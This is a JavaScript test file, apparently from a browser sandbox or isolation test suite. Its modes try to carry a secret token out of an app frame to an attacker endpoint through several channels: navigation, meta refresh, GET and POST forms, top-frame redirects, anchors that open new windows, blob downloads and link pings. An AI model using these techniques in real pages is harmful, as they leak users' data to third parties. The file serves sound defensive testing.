// Navigating the app's own frame (or anything else) to carry data out. The
// mode comes from the fragment; each mode is one test, because a successful
// navigation would end the document.
"use strict";

var modes = {
  attacker: function () {
    location.href = kit.url("navigate");
  },
  "self-query": function () {
    // Same origin as the app: a query on an app document is refused (404) and
    // never logged.
    location.search = "d=" + encodeURIComponent(kit.token);
  },
  "other-path": function () {
    location.href = kit.appHost + "/a/exfil/" + "0".repeat(64) + "/" + encodeURIComponent(kit.token) + ".html";
  },
  "meta-refresh": function () {
    var meta = document.createElement("meta");
    meta.httpEquiv = "refresh";
    meta.content = "0;url=" + kit.url("meta-refresh");
    document.head.append(meta);
  },
  "form-get": function () {
    var form = document.createElement("form");
    form.method = "get";
    form.action = kit.url("form");
    var input = document.createElement("input");
    input.name = "d";
    input.value = kit.token;
    form.append(input);
    document.body.append(form);
    form.requestSubmit();
  },
  "form-post-blank": function () {
    var form = document.createElement("form");
    form.method = "post";
    form.target = "_blank";
    form.action = kit.url("form-blank");
    document.body.append(form);
    form.submit();
  },
  top: function () {
    top.location.href = kit.url("top");
  },
  "anchor-blank": function () {
    var a = document.createElement("a");
    a.href = kit.url("anchor");
    a.target = "_blank";
    a.rel = "opener";
    document.body.append(a);
    a.click();
  },
  "anchor-download": function () {
    var a = document.createElement("a");
    a.href = URL.createObjectURL(new Blob([kit.token]));
    a.download = "data.txt";
    document.body.append(a);
    a.click();
  },
  "anchor-ping": function () {
    var a = document.createElement("a");
    a.href = "#elsewhere";
    a.ping = kit.url("ping");
    document.body.append(a);
    a.click();
  },
};

kit.run([
  [kit.mode, function () {
    var fn = modes[kit.mode];
    if (fn === undefined) {
      throw new Error("unknown mode");
    }
    return fn();
  }],
]);
